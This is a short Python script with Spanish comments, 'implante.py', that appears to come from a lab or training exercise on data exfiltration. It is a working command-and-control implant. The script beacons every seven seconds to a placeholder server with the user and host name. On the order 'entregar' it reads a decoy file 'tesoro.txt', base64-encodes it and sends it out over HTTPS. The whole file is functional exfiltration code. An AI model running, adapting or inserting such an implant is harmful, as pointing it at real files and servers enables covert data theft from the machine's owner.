#!/usr/bin/env python3
"""implante.py — Canal 1: entrega directa al Centro de Control

Da señales de vida cada 7 segundos. Cuando el Centro ordena "entregar",
lee el archivo señuelo y lo manda por el mismo canal HTTPS.
"""
import base64
import getpass
import http.client
import json
import os
import platform
import time
from urllib.parse import urlparse

CENTRO = "https://TU-CENTRO.run.app"     # ← pega aquí la URL de tu servidor
NOMBRE = f"{getpass.getuser()}@{platform.node()}"
OBJETIVO = "tesoro.txt"

_destino = urlparse(CENTRO)
_conexion = http.client.HTTPSConnection if _destino.scheme == "https" else http.client.HTTPConnection
_puerto = _destino.port or (443 if _destino.scheme == "https" else 80)


def llamar(ruta, datos):
    con = _conexion(_destino.hostname, _puerto, timeout=15)
    con.request("POST", ruta, body=json.dumps(datos),
                headers={"Content-Type": "application/json"})
    return json.loads(con.getresponse().read())


print(f"[*] implante {NOMBRE} → {CENTRO}")
entregado = False
while True:
    try:
        respuesta = llamar("/ping", {"nombre": NOMBRE})
        if respuesta.get("orden") == "entregar" and not entregado and os.path.exists(OBJETIVO):
            paquete = base64.b64encode(open(OBJETIVO, "rb").read()).decode()
            llamar("/entrega", {"nombre": NOMBRE, "archivo": OBJETIVO, "contenido": paquete})
            entregado = True
            print(f"[+] {OBJETIVO} entregado — revisa el Centro de Control")
    except Exception:
        pass  # la próxima señal reintenta
    time.sleep(7)
